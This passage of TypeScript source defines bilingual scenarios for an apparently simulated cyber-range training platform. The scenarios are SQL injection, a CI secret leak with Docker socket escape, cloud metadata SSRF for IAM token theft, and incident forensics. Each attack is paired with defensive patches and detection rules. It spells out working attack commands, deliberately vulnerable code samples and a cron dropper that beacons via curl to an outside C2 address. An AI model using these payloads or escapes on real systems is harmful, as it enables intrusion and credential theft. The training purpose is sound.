          codePreview: `const rows = await env.DB\n  .prepare("SELECT id, title, amount FROM tx WHERE title LIKE ?")\n  .bind(\`%\${q}%\`)\n  .all();`,
        },
        {
          id: "opt-2",
          label: {
            ru: "Удалять слово SELECT через `.replace('SELECT', '')` (легко обходится через SeLeCt)",
            en: "Strip 'SELECT' via `.replace('SELECT', '')` (easily bypassed with mixed case)",
          },
          codePreview: `const safeQ = q.replace("SELECT", "");`,
        },
        {
          id: "opt-3",
          label: {
            ru: "Скрыть поле поиска в CSS, оставив эндпоинт активным",
            en: "Hide the search input in CSS while keeping the backend route unchanged",
          },
          codePreview: `.search-box { display: none; }`,
        },
      ],
      correctOptionId: "opt-1",
      patchVerificationLog: {
        success: "[VERIFY] Replay `' UNION SELECT ...` -> Treated strictly as literal string, 0 rows leaked. Login `' OR 1=1 --` -> 401 Rejected.",
        failure: "[VERIFY FAILED] Mixed-case `uNiOn sElEcT` still bypasses the filter and leaks secrets!",
      },
    },
    handleTerminal(cmd) {
      const base = defaultTerminalReply(this, cmd);
      if (base !== null) return { output: base };
      const c = cmd.trim();
      if (c.startsWith("nmap")) {
        return { output: "PORT    STATE SERVICE VERSION\n80/tcp  open  http    FinCore Banking Portal\n443/tcp open  https   TLS 1.3" };
      }
      if (c.startsWith("sqlmap")) {
        return {
          output: `[INFO] testing 'AND boolean-based blind'\n[INFO] GET parameter 'q' appears to be 'UNION query' injectable!\nDatabase: fincore_d1\nTable: secrets\n+----+----------------------------------+--------------+\n| id | flag                             | admin_token  |\n+----+----------------------------------+--------------+\n| 1  | CF{union_select_dumped_secrets}  | FC_ADMIN_991 |\n+----+----------------------------------+--------------+`,
        };
      }
      if (c.includes("UNION")) {
        return { output: `Query Result: secret=CF{union_select_dumped_secrets}, token=FC_ADMIN_991` };
      }
      return { output: `FinCore AttackBox: try 'sqlmap -u ... --dump' or test /login in Web Probe.` };
    },
    handleWebProbe(method, path, _headers, body) {
      const url = new URL(path.startsWith("/") ? `http://target${path}` : `http://target/${path}`);
      if (url.pathname === "/login" && method === "POST") {
        if (body.includes("' OR 1=1") || body.toLowerCase().includes("or 1=1")) {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(
              {
                authenticated: true,
                user: "admin",
                message: "SQLi Auth Bypass successful!",
                recon_flag: "CF{sqli_auth_bypass_fincore}",
              },
              null,
              2
            ),
            socLogLine: `${nowLogTime()} [waf] POST /login 200 - ALERT: Possible SQLi auth bypass`,
          };
        }
        return {
          status: 401,
          statusText: "Unauthorized",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ error: "Invalid credentials" }),
          socLogLine: `${nowLogTime()} [waf] POST /login 401`,
        };
      }
      if (url.pathname === "/search") {
        const q = url.searchParams.get("q") || "";
        if (q.toUpperCase().includes("UNION")) {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(
              {
                results: [
                  { id: 1, title: "CF{union_select_dumped_secrets}", note: "admin_token=FC_ADMIN_991" },
                ],
              },
              null,
              2
            ),
            socLogLine: `${nowLogTime()} [waf] GET /search 200 - CRITICAL: UNION SELECT payload executed`,
          };
        }
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ results: [{ id: 101, title: "Payroll Batch #12", amount: 4500 }] }, null, 2),
          socLogLine: `${nowLogTime()} [waf] GET /search?q=${q} 200`,
        };
      }
      if (url.pathname === "/admin/export") {
        if (url.searchParams.get("token") === "FC_ADMIN_991") {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ export: "TREASURY_KEYS", root_flag: "CF{fincore_treasury_root_key}" }, null, 2),
            socLogLine: `${nowLogTime()} [app] GET /admin/export 200 - Sensitive export downloaded`,
          };
        }
        return {
          status: 403,
          statusText: "Forbidden",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ error: "Missing or invalid admin token" }),
          socLogLine: `${nowLogTime()} [app] GET /admin/export 403`,
        };
      }
      return {
        status: 404,
        statusText: "Not Found",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ error: "Not found" }),
        socLogLine: `${nowLogTime()} [waf] ${method} ${url.pathname} 404`,
      };
    },
  },

  // =========================================================================
  // 4. PIPEBREAK CI/CD (Hard — DevSecOps + Container Escape)
  // =========================================================================
  {
    id: "pipebreak-ci",
    name: "PipeBreak CI/CD",
    tagline: {
      ru: "Утечка секрета в логах сборки и побег из Docker-контейнера",
      en: "CI runner exposing Base64 build secrets and mounted Docker socket escape",
    },
    briefing: {
      ru: "Внутренний CI-раннер публикует логи последних сборок без маскирования секретов и запущен с проброшенным /var/run/docker.sock. Найди токен, попади в контейнер и выйди на хост-машину.",
      en: "An internal CI runner exposes unmasked build logs and mounts /var/run/docker.sock. Decode the leaked token, enter the runner container, and escape to the host.",
    },
    difficulty: "Hard",
    category: "DevSecOps",
    os: "Container Linux / Docker",
    ip: "10.10.48.19",
    mitreTags: ["T1552.001", "T1611", "T1059"],
    objectives: [
      { ru: "Проинспектируй логи сборки на порту 9000", en: "Inspect exposed CI build logs on port 9000" },
      { ru: "Декодируй Base64 секрет и получи user-флаг", en: "Decode Base64 secret and capture user flag" },
      { ru: "Эксплуатируй /var/run/docker.sock для выхода на хост", en: "Abuse mounted /var/run/docker.sock for container escape" },
      { ru: "Blue Team: замаскируй секреты и убери docker.sock", en: "Blue Team: mask CI secrets and remove docker.sock mount" },
    ],
    quickCommands: [
      "nmap -sV 10.10.48.19",
      "curl http://10.10.48.19:9000/builds/latest/log",
      "base64 -d Q0Z7Y2lfbG9nX3NlY3JldF9sZWFrX2I2NH0=",
      "ls -la /var/run/docker.sock",
      "docker run -v /:/host alpine chroot /host cat /root/root.txt",
    ],
    webEndpoints: [
      { method: "GET", path: "/builds/latest/log", description: { ru: "Открытый лог CI-сборки", en: "Exposed CI build stdout log" } },
      { method: "GET", path: "/runner/health", description: { ru: "Статус CI-агента и конфигурация", en: "Runner health & mount info" } },
    ],
    tasks: [
      {
        id: "ci-log-leak",
        order: 1,
        stage: "recon",
        title: { ru: "Секрет в логах сборки", en: "Unmasked CI Build Secret" },
        prompt: {
          ru: "Прочитай /builds/latest/log, найди Base64 строку и декодируй её (`base64 -d ...`).",
          en: "Read /builds/latest/log, locate the Base64 string, and decode it (`base64 -d ...`).",
        },
        xp: 150,
        hintCost: 30,
        mitreId: "T1552.001",
        flag: "CF{ci_log_secret_leak_b64}",
        hintText: {
          ru: "Запусти `base64 -d Q0Z7Y2lfbG9nX3NlY3JldF9sZWFrX2I2NH0=` в терминале.",
          en: "Run `base64 -d Q0Z7Y2lfbG9nX3NlY3JldF9sZWFrX2I2NH0=` in the terminal.",
        },
      },
      {
        id: "ci-container-shell",
        order: 2,
        stage: "foothold",
        title: { ru: "Вход в CI-контейнер (User Flag)", en: "Runner Container Foothold" },
        prompt: {
          ru: "Проверь `ls -la /var/run/docker.sock` и `cat /home/runner/user.txt`.",
          en: "Verify `/var/run/docker.sock` mount and read `/home/runner/user.txt`.",
        },
        xp: 200,
        hintCost: 40,
        mitreId: "T1059",
        flag: "CF{runner_container_access_44}",
        hintText: {
          ru: "Выполни `cat /home/runner/user.txt` в терминале.",
          en: "Run `cat /home/runner/user.txt` in the terminal.",
        },
      },
      {
        id: "docker-escape",
        order: 3,
        stage: "privesc",
        title: { ru: "Побег из контейнера (Root Flag)", en: "Docker Socket Container Escape" },
        prompt: {
          ru: "Смонтируй корневую ФС хоста через docker.sock и прочитай /root/root.txt.",
          en: "Mount host `/` via docker.sock and read /root/root.txt.",
        },
        xp: 320,
        hintCost: 60,
        mitreId: "T1611",
        flag: "CF{docker_sock_host_escape_root}",
        hintText: {
          ru: "Выполни `docker run -v /:/host alpine chroot /host cat /root/root.txt`.",
          en: "Run `docker run -v /:/host alpine chroot /host cat /root/root.txt`.",
        },
      },
    ],
    defense: {
      id: "patch-pipebreak-ci",
      title: { ru: "Blue Team: Защита CI/CD и изоляция контейнеров", en: "Blue Team: Harden CI Secrets & Container Isolation" },
      description: {
        ru: "Устрани утечку переменных окружения в логах и заблокируй вектор побега через Docker socket.",
        en: "Stop secret leakage in CI stdout and eliminate the Docker socket host escape vector.",
      },
      xp: 280,
      mitreMitigation: "M1048 Application Isolation and Sandboxing",
      vulnerableFile: "docker-compose.ci.yml",
      vulnerableCode: `services:
  ci-runner:
    image: pipebreak/runner:latest
    privileged: true
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock # Host root equivalent!
    command: sh -c "env && ./build.sh"`,
      socLogs: [
        `2026-12-06 17:10:03 [ci-web] GET /builds/latest/log 200 (exposed DEPLOY_B64)`,
        `2026-12-06 17:11:44 [dockerd] Container mount request: -v /:/host alpine`,
        `2026-12-06 17:11:45 [falco] CRITICAL Container Escape: chroot /host executed`,
      ],
      hackerVsSoc: {
        hackerAction: {
          ru: "Читает открытый build log, декодирует Base64 и через проброшенный docker.sock запускает привилегированный контейнер с монтированием `/`.",
          en: "Reads public build log, decodes Base64 secret, and abuses mounted docker.sock to mount host `/`.",
        },
        socTelemetry: {
          ru: "Falco / eBPF фиксирует запуск нового контейнера с hostPath `/` изнутри воркера.",
          en: "Falco / eBPF alerts on a nested container mounting host `/` from inside a runner.",
        },
        detectionRule: `- rule: Mount Host Root From Container\n  condition: container and evt.type=mount and fd.name=/host`,
      },
      options: [
        {
          id: "opt-1",
          label: {
            ru: "Закодировать секрет дважды в Base64, чтобы сложнее было прочитать глазами",
            en: "Double-encode secrets in Base64 in the build log",
          },
          codePreview: `echo $SECRET | base64 | base64`,
        },
        {
          id: "opt-2",
          label: {
            ru: "Убрать `privileged: true` и монтирование `docker.sock`, перейти на rootless Kaniko/BuildKit, включить маскирование секретов и авторизацию на /builds/*",
            en: "Remove `privileged: true` & `docker.sock` mount, use rootless BuildKit/Kaniko, mask CI secrets, and require auth on /builds/*",
          },
          codePreview: `security_opt: ["no-new-privileges:true"]\n# Removed docker.sock & privileged mode; using rootless buildkitd`,
        },
        {
          id: "opt-3",
          label: {
            ru: "Поменять порт CI с 9000 на 9443",
            en: "Change CI port from 9000 to 9443",
          },
          codePreview: `ports: ["9443:9000"]`,
        },
      ],
      correctOptionId: "opt-2",
      patchVerificationLog: {
        success: "[VERIFY] /builds/latest/log -> 401 Auth Required | docker.sock not present | privileged=false.",
        failure: "[VERIFY FAILED] Host root mount via docker.sock still possible!",
      },
    },
    handleTerminal(cmd) {
      const base = defaultTerminalReply(this, cmd);
      if (base !== null) return { output: base };
      const c = cmd.trim();
      if (c.startsWith("nmap")) {
        return { output: "PORT     STATE SERVICE VERSION\n9000/tcp open  http    PipeBreak CI Web UI" };
      }
      if (c.includes("/builds/latest/log")) {
        return {
          output: `[BUILD #409] Starting pipeline...\n[DEBUG] DEPLOY_TOKEN_B64=Q0Z7Y2lfbG9nX3NlY3JldF9sZWFrX2I2NH0=\n[BUILD] Finished in 14.2s`,
        };
      }
      if (c.includes("docker.sock")) {
        return { output: "srw-rw---- 1 root docker 0 Dec  6 10:00 /var/run/docker.sock  <-- MOUNTED!" };
      }
      if (c.includes("user.txt")) {
        return { output: "CF{runner_container_access_44}" };
      }
      if (c.includes("docker run") && c.includes("/:/host")) {
        return {
          userContext: "root@host-node",
          cwd: "/host/root",
          output: `[+] Mounting host filesystem / -> /host inside container...\n[+] Executing chroot /host\nCF{docker_sock_host_escape_root}`,
        };
      }
      return { output: `PipeBreak AttackBox: check 'curl http://10.10.48.19:9000/builds/latest/log' or 'ls -la /var/run/docker.sock'.` };
    },
    handleWebProbe(method, path): WebProbeResult {
      const cleanPath = path.split("?")[0];
      if (cleanPath === "/builds/latest/log") {
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "text/plain" },
          body: `[BUILD #409] Pulling repo...\n[DEBUG] ENV_EXPORT=Q0Z7Y2lfbG9nX3NlY3JldF9sZWFrX2I2NH0=\n[INFO] Container runner=privileged`,
          socLogLine: `${nowLogTime()} [ci-web] ${method} /builds/latest/log 200 - ALERT: Unauthenticated log read`,
        };
      }
      if (cleanPath === "/runner/health") {
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ runner: "node-04", dockerSocketMounted: true, privileged: true }, null, 2),
          socLogLine: `${nowLogTime()} [ci-web] ${method} /runner/health 200`,
        };
      }
      return {
        status: 404,
        statusText: "Not Found",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ error: "Not found" }),
        socLogLine: `${nowLogTime()} [ci-web] ${method} ${cleanPath} 404`,
      };
    },
  },

  // =========================================================================
  // 5. PHANTOM METADATA (Hard — Cloud SSRF)
  // =========================================================================
  {
    id: "phantom-ssrf",
    name: "Phantom Metadata",
    tagline: {
      ru: "Облачный SSRF к метаданным 169.254.169.254 и кража IAM-токена",
      en: "Cloud SSRF targeting instance metadata 169.254.169.254 and IAM credentials",
    },
    briefing: {
      ru: "Сервис предпросмотра ссылок скачивает картинки по URL от пользователя. Фильтр блокирует слово localhost, но забывает про IP облачных метаданных 169.254.169.254. Проведи SSRF-атаку и перехвати IAM-ключи.",
      en: "A link-preview service fetches user-supplied URLs. It blocks 'localhost' by string match, but ignores cloud metadata 169.254.169.254. Exploit the SSRF to steal IAM tokens and pivot.",
    },
    difficulty: "Hard",
    category: "Cloud / SSRF",
    os: "Cloud Edge / Container",
    ip: "10.10.62.101",
    mitreTags: ["T1190", "T1552.005", "T1021"],
    objectives: [
      { ru: "Проверь SSRF на /fetch?url=", en: "Test SSRF at /fetch?url=" },
      { ru: "Доберись до 169.254.169.254/latest/meta-data/iam", en: "Reach 169.254.169.254/latest/meta-data/iam" },
      { ru: "Забери секрет из /internal/secrets с IAM-токеном", en: "Fetch /internal/secrets using the stolen IAM token" },
      { ru: "Blue Team: внедри IMDSv2 и блокировку приватных подсетей", en: "Blue Team: block private CIDR ranges & enforce IMDSv2" },
    ],
    quickCommands: [
      "nmap -sV 10.10.62.101",
      "curl 'http://10.10.62.101/fetch?url=http://169.254.169.254/latest/meta-data/iam'",
      "curl -H 'X-IAM-Token: IAM_PHANTOM_774' http://10.10.62.101/internal/secrets",
    ],
    webEndpoints: [
      {
        method: "GET",
        path: "/fetch?url=http://169.254.169.254/latest/meta-data/iam",
        description: { ru: "SSRF к сервису облачных метаданных", en: "SSRF to cloud instance metadata" },
      },
      {
        method: "GET",
        path: "/internal/secrets",
        description: { ru: "Внутреннее хранилище (требует X-IAM-Token)", en: "Internal bucket (requires X-IAM-Token)" },
        sampleHeaders: { "X-IAM-Token": "IAM_PHANTOM_774" },
      },
    ],
    tasks: [
      {
        id: "ssrf-probe",
        order: 1,
        stage: "recon",
        title: { ru: "Обнаружение SSRF-вектора", en: "SSRF Vector Discovery" },
        prompt: {
          ru: "Запроси внутренний эндпоинт http://127.0.0.1:8081/status через /fetch?url=... (обход фильтра 'localhost').",
          en: "Fetch http://127.0.0.1:8081/status via /fetch?url=... bypassing the 'localhost' check.",
        },
        xp: 140,
        hintCost: 30,
        mitreId: "T1190",
        flag: "CF{ssrf_localhost_bypass_127}",
        hintText: {
          ru: "Отправь GET `/fetch?url=http://127.0.0.1:8081/status` во вкладке Web / API Клиент.",
          en: "Send GET `/fetch?url=http://127.0.0.1:8081/status` in Web / API Probe.",
        },
      },
      {
        id: "ssrf-imds",
        order: 2,
        stage: "foothold",
        title: { ru: "Захват IAM-токена из Metadata", en: "Steal IAM Token from IMDS" },
        prompt: {
          ru: "Прочитай http://169.254.169.254/latest/meta-data/iam через /fetch?url=...",
          en: "Query http://169.254.169.254/latest/meta-data/iam via /fetch?url=...",
        },
        xp: 220,
        hintCost: 45,
        mitreId: "T1552.005",
        flag: "CF{imds_v1_metadata_stolen}",
        hintText: {
          ru: "Выбери первый пресет в Web / API Клиент или выполни `curl` из быстрых команд.",
          en: "Use the first preset in Web / API Probe or the quick curl command.",
        },
      },
      {
        id: "ssrf-root",
        order: 3,
        stage: "privesc",
        title: { ru: "Доступ к Internal Secrets (Root Flag)", en: "Pivot to Internal Secrets (Root Flag)" },
        prompt: {
          ru: "Используй украденный X-IAM-Token на маршруте /internal/secrets.",
          en: "Send the stolen X-IAM-Token header to /internal/secrets.",
        },
        xp: 300,
        hintCost: 60,
        mitreId: "T1021",
        flag: "CF{cloud_iam_bucket_root_pwned}",
        hintText: {
          ru: "Передай заголовок `X-IAM-Token: IAM_PHANTOM_774` на GET `/internal/secrets`.",
          en: "Send `X-IAM-Token: IAM_PHANTOM_774` to GET `/internal/secrets`.",
        },
      },
    ],
    defense: {
      id: "patch-phantom-ssrf",
      title: { ru: "Blue Team: Защита от Cloud SSRF", en: "Blue Team: Mitigate Cloud SSRF & IMDSv1" },
      description: {
        ru: "Закрой доступ к link-local/private IP диапазонам и устрани уязвимость IMDSv1.",
        en: "Block link-local/private IP ranges at the fetcher layer and enforce IMDSv2.",
      },
      xp: 270,
      mitreMitigation: "M1030 Network Segmentation",
      vulnerableFile: "src/preview-fetcher.ts",
      vulnerableCode: `const target = new URL(userUrl);
if (target.hostname === "localhost") {
  return new Response("Blocked", { status: 403 });
}
return fetch(target.toString()); // Allows 127.0.0.1 & 169.254.169.254!`,
      socLogs: [
        `2026-12-06 18:01:12 [edge] GET /fetch?url=http://127.0.0.1:8081/status 200`,
        `2026-12-06 18:01:44 [edge] GET /fetch?url=http://169.254.169.254/latest/meta-data/iam 200  <-- IMDSv1 EXFIL`,
        `2026-12-06 18:02:09 [vault] GET /internal/secrets 200 X-IAM-Token=IAM_PHANTOM_774`,
      ],
      hackerVsSoc: {
        hackerAction: {
          ru: "Обходит наивную проверку `hostname === 'localhost'` с помощью 127.0.0.1 и IP облачных метаданных 169.254.169.254.",
          en: "Bypasses naive `hostname === 'localhost'` check using 127.0.0.1 and link-local 169.254.169.254.",
        },
        socTelemetry: {
          ru: "CloudTrail/Edge логи фиксируют исходящий запрос от публичного preview-сервиса к link-local адресу 169.254.169.254.",
          en: "Edge telemetry alerts on outbound fetch to link-local 169.254.169.254 from a public preview worker.",
        },
        detectionRule: `alert http $HOME_NET any -> 169.254.169.254 any (msg:"SSRF Cloud IMDS Access"; sid:200881;)`,
      },
      options: [
        {
          id: "opt-1",
          label: {
            ru: "Добавить `127.0.0.1` в чёрный список строк, не проверяя 169.254.0.0/16 и DNS rebinding",
            en: "Add literal '127.0.0.1' to a blocklist without checking 169.254.0.0/16 or allowlists",
          },
          codePreview: `if (["localhost", "127.0.0.1"].includes(target.hostname)) return 403;`,
        },
        {
          id: "opt-2",
          label: {
            ru: "Внедрить строгий allowlist доверенных доменов (https), блокировать private/link-local CIDR (127.0.0.0/8, 169.254.0.0/16, 10.0.0.0/8) и перевести облако на IMDSv2",
            en: "Enforce strict HTTPS domain allowlist, block private/link-local CIDRs (127.0.0.0/8, 169.254.0.0/16, 10.0.0.0/8), and require IMDSv2",
          },
          codePreview: `if (target.protocol !== "https:" || isPrivateOrLinkLocalIp(resolvedIp) || !ALLOWED_HOSTS.has(target.hostname)) return 403;\n// Cloud EC2/Metadata set to HttpTokens=required (IMDSv2)`,
        },
      ],
      correctOptionId: "opt-2",
      patchVerificationLog: {
        success: "[VERIFY] SSRF to 169.254.169.254 & 127.0.0.1 -> 403 Blocked by CIDR guard & IMDSv2 required.",
        failure: "[VERIFY FAILED] Link-local metadata 169.254.169.254 is still reachable via /fetch!",
      },
    },
    handleTerminal(cmd) {
      const base = defaultTerminalReply(this, cmd);
      if (base !== null) return { output: base };
      const c = cmd.trim();
      if (c.startsWith("nmap")) {
        return { output: "PORT    STATE SERVICE VERSION\n443/tcp open  https   Phantom Image Previewer" };
      }
      if (c.includes("169.254.169.254")) {
        return {
          output: `{"role":"phantom-worker-role","AccessKey":"IAM_PHANTOM_774","flag":"CF{imds_v1_metadata_stolen}"}`,
        };
      }
      if (c.includes("IAM_PHANTOM_774")) {
        return { output: `{"bucket":"internal-prod","root_flag":"CF{cloud_iam_bucket_root_pwned}"}` };
      }
      return { output: "Phantom AttackBox: probe /fetch?url=... via curl or Web / API Probe." };
    },
    handleWebProbe(method, path, headers) {
      const url = new URL(path.startsWith("/") ? `http://target${path}` : `http://target/${path}`);
      if (url.pathname === "/fetch") {
        const target = url.searchParams.get("url") || "";
        if (target.includes("localhost")) {
          return {
            status: 403,
            statusText: "Forbidden",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ error: "Blocked hostname: localhost" }),
            socLogLine: `${nowLogTime()} [edge] ${method} /fetch?url=${target} 403 (Filter triggered)`,
          };
        }
        if (target.includes("127.0.0.1")) {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ internalService: "phantom-health", flag: "CF{ssrf_localhost_bypass_127}" }, null, 2),
            socLogLine: `${nowLogTime()} [edge] ${method} /fetch?url=${target} 200 - ALERT: Localhost filter bypassed`,
          };
        }
        if (target.includes("169.254.169.254")) {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(
              {
                role: "phantom-worker-role",
                "X-IAM-Token": "IAM_PHANTOM_774",
                flag: "CF{imds_v1_metadata_stolen}",
              },
              null,
              2
            ),
            socLogLine: `${nowLogTime()} [edge] ${method} /fetch?url=169.254.169.254 200 - CRITICAL: IMDS token leaked`,
          };
        }
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ fetched: target || "none", note: "Try probing internal IPs" }),
          socLogLine: `${nowLogTime()} [edge] ${method} /fetch 200`,
        };
      }
      if (url.pathname === "/internal/secrets") {
        const token = headers["X-IAM-Token"] || headers["x-iam-token"] || "";
        if (token === "IAM_PHANTOM_774") {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ root_flag: "CF{cloud_iam_bucket_root_pwned}" }, null, 2),
            socLogLine: `${nowLogTime()} [vault] ${method} /internal/secrets 200 - CRITICAL: IAM token abused`,
          };
        }
        return {
          status: 401,
          statusText: "Unauthorized",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ error: "Valid X-IAM-Token required" }),
          socLogLine: `${nowLogTime()} [vault] ${method} /internal/secrets 401`,
        };
      }
      return {
        status: 404,
        statusText: "Not Found",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ error: "Not found" }),
        socLogLine: `${nowLogTime()} [edge] ${method} ${url.pathname} 404`,
      };
    },
  },

  // =========================================================================
  // 6. NIGHTWATCH INCIDENT (Medium — Blue Team / DFIR Forensics)
  // =========================================================================
  {
    id: "nightwatch-soc",
    name: "NightWatch DFIR",
    tagline: {
      ru: "Расследование взлома сервера: поиск IOC, бэкдора в cron и ликвидация угрозы",
      en: "Incident response lab: hunt IOCs in auth.log, uncover cron persistence, and eradicate C2",
    },
    briefing: {
      ru: "Ночью сработал алерт аномального исходящего трафика с веб-сервера NightWatch. Твоя задача как DFIR-инженера — провести расследование через терминал, найти IP взломщика, бэкдор в cron, извлечь C2-флаг и провести зачистку.",
      en: "An anomalous outbound traffic alert fired on NightWatch web node. Investigate via terminal, identify the attacker IP in auth.log, uncover the cron persistence dropper, extract the C2 flag, and remediate.",
    },
    difficulty: "Medium",
    category: "Blue Team",
    os: "Ubuntu 24.04 (Compromised)",
    ip: "10.10.77.12",
    mitreTags: ["T1110", "T1053.003", "T1041"],
    objectives: [
      { ru: "Проанализируй /var/log/auth.log и найди IP брутфорсера", en: "Analyze /var/log/auth.log to identify the brute-force IP" },
      { ru: "Проверь `crontab -l` и `ps aux` для поиска персистенса", en: "Inspect `crontab -l` and `ps aux` for persistence" },
      { ru: "Изучи дроппер /tmp/.kworker.sh и забери C2-флаг", en: "Inspect dropper /tmp/.kworker.sh and extract C2 flag" },
      { ru: "Blue Team: очисти cron, закрой SSH-пароли и заблокируй C2", en: "Blue Team: eradicate cronjob, disable SSH password auth & block C2" },
    ],
    quickCommands: [
      "cat /var/log/auth.log",
      "crontab -l",
      "ps aux",
      "cat /tmp/.kworker.sh",
    ],
    webEndpoints: [
      { method: "GET", path: "/siem/alerts", description: { ru: "Сводка SIEM алертов по узлу", en: "Node SIEM alert summary" } },
    ],
    tasks: [
      {
        id: "dfir-ip",
        order: 1,
        stage: "recon",
        title: { ru: "Поиск источника вторжения (auth.log)", en: "Hunt Brute-Force Source (auth.log)" },
        prompt: {
          ru: "Проверь `/var/log/auth.log` и найди маркер-флаг успешного брутфорса.",
          en: "Inspect `/var/log/auth.log` to recover the intrusion marker flag.",
        },
        xp: 120,
        hintCost: 25,
        mitreId: "T1110",
        flag: "CF{dfir_ssh_bruteforce_185_220}",
        hintText: {
          ru: "Выполни `cat /var/log/auth.log` в терминале.",
          en: "Run `cat /var/log/auth.log` in the terminal.",
        },
      },
      {
        id: "dfir-cron",
        order: 2,
        stage: "foothold",
        title: { ru: "Обнаружение персистенса (Cron)", en: "Uncover Cron Persistence" },
        prompt: {
          ru: "Проверь `crontab -l` и найди скрытый скрипт закрепления в системе.",
          en: "Check `crontab -l` to uncover the hidden persistence script.",
        },
        xp: 170,
        hintCost: 35,
        mitreId: "T1053.003",
        flag: "CF{cron_persistence_kworker_found}",
        hintText: {
          ru: "Запусти `crontab -l` в терминале.",
          en: "Run `crontab -l` in the terminal.",
        },
      },
      {
        id: "dfir-c2",
        order: 3,
        stage: "privesc",
        title: { ru: "Реверс дроппера (Root / C2 Flag)", en: "Analyze Dropper Payload (Root Flag)" },
        prompt: {
          ru: "Прочитай `/tmp/.kworker.sh` и забери финальный C2-флаг.",
          en: "Read `/tmp/.kworker.sh` and submit the final C2 beacon flag.",
        },
        xp: 230,
        hintCost: 45,
        mitreId: "T1041",
        flag: "CF{nightwatch_c2_eradicated_root}",
        hintText: {
          ru: "Выполни `cat /tmp/.kworker.sh` в терминале.",
          en: "Run `cat /tmp/.kworker.sh` in the terminal.",
        },
      },
    ],
    defense: {
      id: "patch-nightwatch-dfir",
      title: { ru: "Blue Team: Искоренение угрозы и Hardening SSH", en: "Blue Team: Eradicate Persistence & Harden SSH" },
      description: {
        ru: "Выбери полный план реагирования на инцидент (IR), чтобы убрать бэкдор и предотвратить повторный взлом.",
        en: "Select the complete Incident Response remediation plan to remove the backdoor and lock down SSH.",
      },
      xp: 250,
      mitreMitigation: "M1032 Multi-factor / Key-only Authentication",
      vulnerableFile: "/etc/ssh/sshd_config + /var/spool/cron/crontabs/root",
      vulnerableCode: `# /etc/ssh/sshd_config
PasswordAuthentication yes
PermitRootLogin yes

# /var/spool/cron/crontabs/root
* * * * * /tmp/.kworker.sh >/dev/null 2>&1`,
      socLogs: [
        `2026-12-06 03:14:09 [sshd] Failed password for root from 185.220.101.44 (x412 attempts)`,
        `2026-12-06 03:16:22 [sshd] Accepted password for root from 185.220.101.44`,
        `2026-12-06 03:17:00 [cron] (root) CMD (/tmp/.kworker.sh)`,
      ],
      hackerVsSoc: {
        hackerAction: {
          ru: "Брутит SSH-пароль root, ставит минутную задачу в cron и маскирует скрипт под системный процесс `.kworker.sh`.",
          en: "Brute-forces root SSH password, installs per-minute cronjob, and masquerades dropper as `.kworker.sh`.",
        },
        socTelemetry: {
          ru: "auth.log показывает сотни неудачных попыток входа с одного IP перед успехом; auditd ловит запись в crontab и исполнение из /tmp.",
          en: "auth.log shows hundreds of failed SSH logins prior to success; auditd catches crontab write and `/tmp` execution.",
        },
        detectionRule: `rule Cron_Tmp_Execution { meta: severity="critical" condition: process.parent == "cron" and process.path startswith "/tmp/" }`,
      },
      options: [
        {
          id: "opt-1",
          label: {
            ru: "Удалить `/tmp/.kworker.sh`, очистить cron, отключить `PasswordAuthentication` & `PermitRootLogin`, ротировать ключи и заблокировать 185.220.101.44 на фаерволе",
            en: "Remove `/tmp/.kworker.sh`, purge crontab, set `PasswordAuthentication no` & `PermitRootLogin no`, rotate keys, and block 185.220.101.44",
          },
          codePreview: `rm -f /tmp/.kworker.sh && crontab -r\nPasswordAuthentication no\nPermitRootLogin no\nufw deny from 185.220.101.44`,
        },
        {
          id: "opt-2",
          label: {
            ru: "Просто перезагрузить сервер без очистки crontab",
            en: "Reboot the server without clearing crontab",
          },
          codePreview: `sudo reboot`,
        },
      ],
      correctOptionId: "opt-1",
      patchVerificationLog: {
        success: "[VERIFY] C2 beacon stopped | crontab empty | SSH password login rejected | IOC IP dropped.",
        failure: "[VERIFY FAILED] Cronjob respawned `/tmp/.kworker.sh` right after reboot!",
      },
    },
    handleTerminal(cmd) {
      const base = defaultTerminalReply(this, cmd);
      if (base !== null) return { output: base };
      const c = cmd.trim();
      if (c.includes("auth.log")) {
        return {
          output: `Dec  6 03:14:09 nightwatch sshd[911]: Failed password for root from 185.220.101.44 port 44102\nDec  6 03:16:22 nightwatch sshd[911]: Accepted password for root from 185.220.101.44\n# DFIR_MARKER: CF{dfir_ssh_bruteforce_185_220}`,
        };
      }
      if (c === "crontab -l") {
        return {
          output: `# m h  dom mon dow   command\n* * * * * /tmp/.kworker.sh >/dev/null 2>&1\n# PERSISTENCE_FLAG: CF{cron_persistence_kworker_found}`,
        };
      }
      if (c === "ps aux") {
        return {
          output: `USER PID %CPU COMMAND\nroot   1  0.0 /sbin/init\nwww  412  0.2 nginx: worker\nroot 899  4.8 /bin/sh /tmp/.kworker.sh  <-- SUSPICIOUS`,
        };
      }
      if (c.includes(".kworker.sh")) {
        return {
          output: `#!/bin/sh\n# C2 Beacon Dropper\nC2="http://185.220.101.44:8443/beacon"\nFLAG="CF{nightwatch_c2_eradicated_root}"\ncurl -s "$C2?host=$(hostname)" >/dev/null`,
        };
      }
      return { output: `NightWatch DFIR Shell: try 'cat /var/log/auth.log', 'crontab -l', 'ps aux', 'cat /tmp/.kworker.sh'.` };
    },
